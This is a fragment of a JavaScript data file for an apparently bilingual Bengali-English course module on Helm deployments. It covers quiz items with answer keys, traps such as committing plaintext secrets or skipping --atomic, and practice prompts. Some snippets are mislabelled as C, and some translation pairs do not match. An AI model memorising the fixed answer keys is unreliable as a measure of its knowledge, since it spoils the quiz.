      { id: "dev-hl-q1", question: t("`helm upgrade --install api ./chart --atomic --timeout 3m` চালালে নতুন পড ৩ মিনিটেও Ready না হলে কী ঘটবে?", "If new pods fail readiness during `helm upgrade --atomic --timeout 3m`:"), options: [t("Helm স্বয়ংক্রিয়ভাবে **আগের সুস্থ রিভিশনে রোলব্যাক** করে!", "Helm automatically **rolls back to the prior healthy revision**!"), t("পুরো ক্লাস্টার ডিলিট হয়", "Deletes cluster"), t("ভাঙা অবস্থায় রেখে দেয়", "Leaves broken state")], correctIndex: 0, explanation: t("`--atomic` অটোমেটিক্যালি `--wait` + রোলব্যাক চালু করে।", "Eliminates half-broken deployments in CI.") },
      { id: "dev-hl-q2", question: t("`helm rollback api 2` চালানোর পর ডেটাবেসের নতুন কলাম/মাইগ্রেশনের কী হবে?", "After running `helm rollback api 2`, what happens to database schema migrations applied by revision 3?"), options: [t("কিছুই হবে না — Helm কেবল **K8s রিসোর্স** রোলব্যাক করে, DB স্কিমা নয়!", "Nothing — Helm reverts **K8s manifests only**, never DB schema/data!"), t("DB অটো-রোলব্যাক হয়", "DB auto-reverts"), t("সব টেবিল ডিলিট হয়", "Drops tables")], correctIndex: 0, explanation: t("এ জন্যই Expand-Contract মাইগ্রেশন অপরিহার্য।", "Ensure old code still runs against the expanded schema.") },
      { id: "dev-hl-q3", question: t("`values-prod.yaml` ফাইলে সরাসরি `dbPassword: \"S3cr3t!\"` রেখে গিটে পুশ করলে কী ঝুঁকি?", "Committing plaintext `dbPassword` inside `values-prod.yaml` causes:"), options: [t("গিট হিস্টোরিতে পাসওয়ার্ড ফাঁস + K8s রিলিজ হিস্টোরিতে প্লেইনটেক্সট স্টোরেজ!", "Leaks credentials into Git history & Helm release secrets!"), t("Helm অটো-এনক্রিপ্ট করে দেয়", "Auto-encrypted"), t("কোনো ঝুঁকি নেই", "Safe")], correctIndex: 0, explanation: t("External Secrets Operator / Vault / KMS দিয়ে রানটাইমে সিক্রেট আনো।", "Inject secrets externally at runtime.") },
      { id: "dev-hl-q4", question: t("ক্লাস্টারে না পাঠিয়েই Helm টেমপ্লেট থেকে তৈরি চূড়ান্ত YAML লোকালি দেখার কমান্ড?", "Command to render final Kubernetes YAML locally without touching a cluster?"), options: [t("`helm template my-app ./chart -f values-prod.yaml`", "`helm template my-app ./chart -f values-prod.yaml`"), t("`helm delete --all`", "`helm delete --all`"), t("`helm repo drop`", "`helm repo drop`")], correctIndex: 0, explanation: t("CI-তে `helm lint` + `helm template | kubeconform` চালালে ৯০% YAML ভুল আগেই ধরা পড়ে।", "Pair local rendering with schema validation in CI.") },
      { id: "dev-hl-q5", question: t("একটি ডেভেলপার `kubectl edit deployment my-app` দিয়ে সরাসরি লাইভ ক্লাস্টারে পরিবর্তন করল (Helm ছাড়াই)। পরের `helm upgrade`-এ কী হবে?", "Someone hot-edits a Helm-managed Deployment via `kubectl edit`. On the next `helm upgrade`:"), options: [t("Helm **ড্রিফট ওভাররাইট** করে সেই ম্যানুয়াল ফিক্স মুছে ফেলতে পারে!", "Helm can overwrite or revert the manual out-of-band edit!"), t("ম্যানুয়াল চেঞ্জ গিটে অটো-কমিট হয়", "Auto-commits to Git"), t("কিছুই বদলায় না", "No conflict")], correctIndex: 0, explanation: t("সকল পরিবর্তন গিট ও `values`/Chart-এর মাধ্যমেই করো (GitOps!)।", "Treat live clusters strictly as read-only outputs of Git.") },
    ],
    furtherReading: [REF_HELM_DOCS, REF_HELM_QUICK],
    deepChapter: {
      primer: { title: t("প্রি-ফ্লাইট", "Pre-Flight"), intro: t("৩টি কী-কনসেপ্ট:", "Core concepts:"), terms: [{ term: "Chart", meaning: t("Kubernetes রিসোর্স টেমপ্লেটের ভার্সনড প্যাকেজ।", "Reusable versioned bundle of K8s templates.") }, { term: "Release", meaning: t("ক্লাস্টারে ইনস্টল করা একটি Chart-এর নির্দিষ্ট লাইভ ইনস্ট্যান্স।", "Deployed instance tracked with revision history.") }, { term: "Drift", meaning: t("গিট/Chart-এর বাইরে সরাসরি `kubectl edit` করার কারণে হওয়া অমিল।", "Divergence between declared Git state and live cluster.") }] },
      naiveExample: { heading: t("ভুল: `:latest` ও `--atomic`-হীন Upgrade", "Naive: Plaintext Values & Non-Atomic Upgrade"), intro: t("ভাঙা কনফিগে প্রোডাকশন আধা-মৃত অবস্থায় আটকে থাকে।", "Without `--atomic`, bad configs linger in prod until manually rolled back."), lang: "c", code: `/* BAD: helm upgrade api ./chart --set dbPassword=1234  (no --atomic!) */`, output: `Password exposed in shell history & broken release left stuck!`, whyItFailed: [t("External Secrets + `--atomic --timeout 5m` ব্যবহার করো।", "Inject secrets externally and enable atomic rollbacks.")] },
      microSteps: [{ stepTitle: t("ধাপ ১: CI Schema Validation", "Step 1: Lint + Render in GitHub Actions"), explain: t("প্রতিটি PR-এ `helm lint` ও `helm template` চালিয়ে ভাঙা YAML আগেই আটকাও।", "Validate templates in CI before merge."), lang: "c", code: `/* helm lint ./chart && helm template api ./chart -f values-prod.yaml > /dev/null */`, output: `Catches missing values & YAML typos in 2 seconds`, breakdown: [t("এতে ডিপ্লয়মেন্ট-সময় ক্র্যাশ কমে প্রায় শূন্যে নামে।", "Shift K8s errors left into PRs.")] }],
      traps: [
        { title: t("Trap 1: Secrets in `values-prod.yaml`", "Git Secret Leak"), severity: "security", lang: "c", incorrectCode: `/* values-prod.yaml: apiKey: "sk_live_..." */`, errorOutput: `Secret exposed to entire repo + cluster history!`, correctCode: `/* Reference secretKeyRef populated by External Secrets / Vault */`, explanation: t("গিটে কখনো কাঁচা সিক্রেট রাখবে না।", "Use external secret managers.") },
        { title: t("Trap 2: Omitting `--atomic`", "Broken Half-Rolled Deploy"), severity: "crash", lang: "c", incorrectCode: `/* helm upgrade api ./chart -f values-prod.yaml */`, errorOutput: `Bad image leaves release stuck in Failed/ImagePullBackOff!`, correctCode: `/* helm upgrade --install api ./chart -f values-prod.yaml --atomic --timeout 5m */`, explanation: t("ফেইল হলে অটো-রোলব্যাক নিরাপদ।", "Always pass `--atomic` in automated CD.") },
        { title: t("Trap 3: Direct `kubectl edit` Drift", "Lost Hotfix"), severity: "crash", lang: "c", incorrectCode: `/* Hot-patching env var directly with kubectl edit deploy/api */`, errorOutput: `Next CI helm upgrade silently wipes the hotfix!`, correctCode: `/* Commit every fix to Git values/chart and deploy via CD */`, explanation: t("GitOps মেনে সব চেঞ্জ গিট দিয়ে পাঠাও।", "Keep Git as the single source of truth.") },
      ],
      advancedDive: { heading: t("Mid → Staff+ Probes", "Mid → Staff+ Probes"), intro: t("আরও গভীরে:", "Follow-ups:"), blocks: [{ title: t("Mid → Staff Probe", "Mid → Staff Probe"), body: t("**Mid:** `Chart` বনাম `Release`? **Senior:** ArgoCD দিয়ে **Helm Chart** রেন্ডার করে চালালে কনফিগ ড্রিফট স্বয়ংক্রিয়ভাবে কীভাবে ঠিক হয় (`selfHeal: true`)? **Staff+:** ৫০টি মাইক্রোসার্ভিসের জন্য ৫০টি আলাদা Helm Chart নয় বরং ১টি **Shared Library Chart** ও `values` স্কিমা ভ্যালিডেশন (`values.schema.json`) কীভাবে গভার্নেন্স সহজ করে?", "**Staff+:** Standardize 50 services on one reviewed library chart + `values.schema.json`.") }], checklist: [t("`helm lint` + `template` CI-তে।", "CI chart linting."), t("`--atomic` + zero secrets in Git।", "Atomic deploys & external secrets.")] },
      practicePrompt: { title: t("মিনি চ্যালেঞ্জ: Validate a Values Override", "Mini Challenge: Clean Helm Diff Plan"), prompt: t("একটি `values-prod.yaml` সাজিয়ে দেখাও যেখানে `replicaCount: 3`, `:sha` ট্যাগ ও `secretKeyRef` রেফারেন্স আছে।", "Author a secret-free production values snippet referencing external secrets."), hint: t("`existingSecret` ব্যবহার করো, কাঁচা পাসওয়ার্ড নয়।", "Never embed literal secrets."), lang: "c", sampleSolution: `// replicaCount: 3, image.tag: "sha-abc123", envFromSecret: "orders-prod-secrets"`, variationTwists: [{ title: t("Schema Guard", "Add `values.schema.json`"), prompt: t("খালি `image.tag` বা `replicaCount < 2` হলে `helm template` কীভাবে ফেইল করবে ডিজাইন করো।", "Enforce prod invariants via JSON Schema.") }, { title: t("Rollback Drill", "Expand-Contract"), prompt: t("কোনো নতুন DB কলাম যোগ করার পর `helm rollback` চালালে পুরোনো কোড যাতে না ভাঙে তার প্ল্যান লেখো।", "Keep rollback safe across DB changes.") }] },
      nextBridge: { text: t("অভিনন্দন! **Wave A** (`Networking`, `Cybersecurity & AI`, `DevOps & Kubernetes`) সম্পূর্ণ সম্পন্ন! এবার চাইলে **Wave B** (`System Design`, `Databases`, `PostgreSQL`) শুরু করতে পারো।", "Wave A complete across Networking, Cybersecurity, and DevOps! Ready for Wave B (`System Design`, `Databases`, `PostgreSQL`)."), nextSlug: "devops-sre-reliability-incidents", nextTitle: t("SRE Reliability & Incidents", "SRE Reliability & Incidents") },
    },
  },
];
